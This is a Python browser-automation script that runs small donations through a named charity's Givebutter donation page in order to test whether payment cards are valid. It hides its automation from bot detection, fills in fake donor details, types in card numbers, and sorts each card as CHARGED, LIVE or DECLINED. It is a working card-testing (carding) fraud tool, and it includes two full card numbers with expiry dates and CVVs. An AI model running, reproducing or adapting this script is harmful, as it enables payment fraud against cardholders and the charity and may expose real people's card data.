import asyncio
import json
import random
import sys
import time
from playwright.async_api import async_playwright

sys.stdout.reconfigure(line_buffering=True)


async def check_givebutter(card_input):
    parts = card_input.replace("/", "|").split("|")
    if len(parts) < 4:
        return {"status": "ERROR", "message": "Invalid Format"}

    cc, mm, yy, cvv = parts[0].strip(), parts[1].strip(), parts[2].strip(), parts[3].strip()
    if len(yy) == 2:
        yy = "20" + yy

    async with async_playwright() as pw:
        browser = await pw.chromium.launch(headless=True, args=[
            "--no-sandbox", "--disable-setuid-sandbox", "--disable-dev-shm-usage",
            "--disable-blink-features=AutomationControlled"
        ])
        ctx = await browser.new_context(
            user_agent="Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36",
            viewport={"width": 412, "height": 915},
            locale="en-US",
            is_mobile=True,
            has_touch=True
        )
        await ctx.add_init_script("Object.defineProperty(navigator, 'webdriver', {get: () => undefined});")
        page = await ctx.new_page()

        # تتبع كل الـ requests
        all_requests = []
        all_responses = []

        async def on_request(request):
            url = request.url or ""
            if "campaign-api" in url or "stripe.com" in url:
                try:
                    post_data = request.post_data
                except:
                    post_data = None
                all_requests.append({
                    "method": request.method,
                    "url": url[:200],
                    "post_data": post_data[:500] if post_data else None
                })

        async def on_response(response):
            url = response.url or ""
            if "campaign-api" in url or "stripe.com" in url:
                try:
                    body = await response.text()
                except:
                    body = ""
                all_responses.append({
                    "status": response.status,
                    "url": url[:200],
                    "body": body[:1000]
                })

        page.on("request", on_request)
        page.on("response", on_response)

        start_time = time.time()
        final_state = {"status": None, "success": False, "insufficient": False}

        try:
            print("[*] Opening Givebutter...", flush=True)
            await page.goto("https://givebutter.com/embed/c/mfspdx", wait_until="networkidle", timeout=60000)

            target_frame = None
            for _ in range(40):
                for f in page.frames:
                    if "givebutter.com" in (f.url or "") and "embed" in (f.url or ""):
                        target_frame = f
                        break
                if target_frame:
                    break
                await page.wait_for_timeout(500)

            if not target_frame:
                return {"status": "ERROR", "message": "iframe not found"}

            print("[+] iframe loaded", flush=True)
            await page.wait_for_timeout(5000)

            # ============================================================
            # STEP 1: Choose amount
            # ============================================================
            print("\n[*] STEP 1: amount + email...", flush=True)
            try:
                amt = target_frame.locator('input#amountOtherInput').first
                if await amt.count() > 0:
                    await amt.click()
                    await amt.fill("")
                    await amt.type("1", delay=50)
                    print("[+] Amount = 1", flush=True)
            except Exception as e:
                print(f"[!] Amount error: {e}", flush=True)

            try:
                email = target_frame.locator('input[name="email"]').first
                if await email.count() > 0:
                    await email.click()
                    await email.fill(f"wafa{random.randint(1000, 9999)}@gmail.com")
                    print("[+] Email filled", flush=True)
            except:
                pass

            await page.wait_for_timeout(1500)

            print("[*] Step 1: clicking Continue...", flush=True)
            try:
                btn = target_frame.locator('button[type="submit"]:has-text("Continue")').first
                if await btn.count() > 0 and await btn.is_visible():
                    await btn.click(timeout=5000)
                    print("[+] Step 1 Continue clicked", flush=True)
                    await page.wait_for_timeout(3000)
            except Exception as e:
                print(f"[!] Step 1 Continue error: {e}", flush=True)

            # ============================================================
            # STEP 2: Additional info
            # ============================================================
            print("\n[*] STEP 2: comment + continue...", flush=True)
            await page.wait_for_timeout(3000)

            # املأ الكومنت
            try:
                comment = target_frame.locator('textarea[name="comment"], textarea').first
                if await comment.count() > 0:
                    await comment.click()
                    await comment.fill("Gfg")
                    print("[+] Comment filled", flush=True)
            except:
                pass

            # اطبع الأزرار الظاهرة
            print("[*] Step 2: visible buttons:", flush=True)
            buttons = await target_frame.locator('button:visible').all()
            for i, b in enumerate(buttons):
                try:
                    txt = await b.inner_text()
                    print(f"  [{i}] '{txt.strip()}'", flush=True)
                except:
                    pass

            # دوس Continue
            try:
                btn = target_frame.locator('button[type="submit"]:has-text("Continue")').last
                if await btn.count() > 0 and await btn.is_visible():
                    await btn.click(timeout=5000)
                    print("[+] Step 2 Continue clicked", flush=True)
                    await page.wait_for_timeout(4000)
                else:
                    print("[*] Step 2 Continue not visible", flush=True)
            except Exception as e:
                print(f"[!] Step 2 Continue error: {e}", flush=True)

            # ============================================================
            # STEP 3: Summary
            # ============================================================
            print("\n[*] STEP 3: payment page...", flush=True)
            await page.wait_for_timeout(4000)

            # اختار الكارت
            print("[*] Step 3: selecting Credit/Debit Card...", flush=True)
            try:
                card = target_frame.locator('input#card').first
                if await card.count() > 0:
                    await card.click(force=True)
                    print("[+] #card clicked", flush=True)
                    await page.wait_for_timeout(3000)
            except Exception as e:
                print(f"[!] #card error: {e}", flush=True)

            await page.wait_for_timeout(2000)

            # اطبع الأزرار الظاهرة
            print("[*] Step 3: visible buttons:", flush=True)
            buttons = await target_frame.locator('button:visible').all()
            for i, b in enumerate(buttons):
                try:
                    txt = await b.inner_text()
                    print(f"  [{i}] '{txt.strip()}'", flush=True)
                except:
                    pass

            # املأ البيانات
            print("[*] Step 3: filling billing info...", flush=True)
            for field, value in [
                ('input[name="first_name"]', "Wafa"),
                ('input[name="last_name"]', "Bro"),
                ('input[name="email"]', f"wafa{random.randint(1000, 9999)}@gmail.com"),
                ('input[name="phone_raw"]', "2017756865"),
                ('input[name="address_1"]', "W232N2950 Roundy Cir E"),
                ('input[name="city"]', "Pewaukee"),
                ('input[name="zipcode"]', "53072"),
            ]:
                try:
                    el = target_frame.locator(field).first
                    if await el.count() > 0 and await el.is_visible():
                        await el.click(force=True)
                        await el.fill("")
                        await el.type(value, delay=30)
                        print(f"[+] Filled {field}", flush=True)
                except:
                    pass

            try:
                state = target_frame.locator('select[name="state"]').first
                if await state.count() > 0:
                    await state.select_option("WI")
                    print("[+] State = WI", flush=True)
            except:
                pass

            await page.wait_for_timeout(2000)

            # Stripe iframe
            print("[*] Step 3: looking for Stripe iframe...", flush=True)
            card_frame = None
            for _ in range(30):
                for f in page.frames:
                    if "js.stripe.com" in (f.url or "") and "elements-inner-payment" in (f.url or ""):
                        card_frame = f
                        break
                if card_frame:
                    break
                await page.wait_for_timeout(1000)

            if not card_frame:
                return {"status": "ERROR", "message": "Stripe iframe not found"}

            print("[+] Stripe iframe found", flush=True)
            await page.wait_for_timeout(2000)

            async def type_card(selectors, value):
                for sel in selectors:
                    try:
                        loc = card_frame.locator(sel).first
                        if await loc.count() > 0:
                            await loc.click()
                            await page.keyboard.type(value, delay=100)
                            await page.keyboard.press("Tab")
                            await page.wait_for_timeout(500)
                            return True
                    except:
                        continue
                return False

            print("[*] Typing card...", flush=True)
            await type_card(['input[name="cardnumber"]', 'input[name="number"]', 'input[autocomplete="cc-number"]'], cc)
            await type_card(['input[name="exp-date"]', 'input[name="expiry"]', 'input[autocomplete="cc-exp"]'], f"{mm}/{yy[-2:]}")
            await type_card(['input[name="cvc"]', 'input[autocomplete="cc-csc"]'], cvv)
            print("[+] Card typed", flush=True)

            await page.wait_for_timeout(3000)

            # دوس Pay
            print("[*] Step 3: clicking Pay...", flush=True)
            pay_clicked = False
            for txt in ["Pay $1.00", "Pay", "Donate", "Give", "Submit", "Complete"]:
                try:
                    btn = target_frame.locator(f'button:has-text("{txt}")').last
                    if await btn.count() > 0 and await btn.is_visible():
                        await btn.click(timeout=8000)
                        print(f"[+] '{txt}' clicked", flush=True)
                        pay_clicked = True
                        break
                except:
                    continue

            if not pay_clicked:
                print("[!] Pay button not found, trying all buttons...", flush=True)
                all_btns = await target_frame.locator('button:visible').all()
                for b in all_btns:
                    try:
                        txt = (await b.inner_text()).strip()
                        if "Pay" in txt or "$" in txt:
                            await b.click(timeout=5000)
                            print(f"[+] clicked '{txt}'", flush=True)
                            pay_clicked = True
                            break
                    except:
                        pass

            # انتظار الرد (80 ثانية)
            print("[*] Waiting for result (max 80s)...", flush=True)
            end_time = time.time() + 80
            while time.time() < end_time:
                try:
                    page_text = await target_frame.evaluate("() => document.body ? document.body.innerText : ''")
                    if "Thank you for supporting" in page_text:
                        final_state["success"] = True
                        final_state["status"] = "CHARGED"
                        print("[+] SUCCESS in page!", flush=True)
                        break
                except:
                    pass

                # فحص الردود اللي فيها insufficient
                for r in all_responses:
                    body_low = r["body"].lower()
                    if "insufficient" in body_low and "funds" in body_low and "payment_intent" in r["url"]:
                        final_state["insufficient"] = True
                        final_state["status"] = "LIVE"
                        break

                if final_state["status"] == "LIVE":
                    break

                await page.wait_for_timeout(1000)

            elapsed = round(time.time() - start_time, 2)
            print(f"\n[*] Done in {elapsed}s", flush=True)

            # اطبع كل الـ requests
            print("\n========== REQUESTS ==========", flush=True)
            for i, r in enumerate(all_requests):
                print(f"[REQ {i+1}] {r['method']} {r['url']}", flush=True)
                if r['post_data']:
                    print(f"   BODY: {r['post_data'][:300]}", flush=True)

            # اطبع كل الـ responses
            print("\n========== RESPONSES ==========", flush=True)
            for i, r in enumerate(all_responses):
                print(f"[RES {i+1}] {r['status']} {r['url']}", flush=True)
                print(f"   BODY: {r['body'][:500]}", flush=True)

            if final_state["success"]:
                return {"status": "CHARGED", "message": "Thank you for supporting Metropolitan Family Service!", "time": elapsed}
            elif final_state["insufficient"]:
                return {"status": "LIVE", "message": "INSUFFICIENT_FUNDS", "time": elapsed}
            else:
                return {"status": "DECLINED", "message": "No charge", "time": elapsed}

        except Exception as e:
            return {"status": "ERROR", "message": f"Exception: {str(e)[:150]}"}
        finally:
            await browser.close()


async def main():
    cards = [
        "4194997006354661|12|26|176",
        "4141700004947146|03|2027|689"
    ]

    for card in cards:
        print(f"\n{'=' * 60}", flush=True)
        print(f"[*] Checking: {card}", flush=True)
        print(f"{'=' * 60}", flush=True)
        result = await check_givebutter(card)
        print(f"\n[+] FINAL: {result}", flush=True)


if __name__ == "__main__":
    asyncio.run(main())
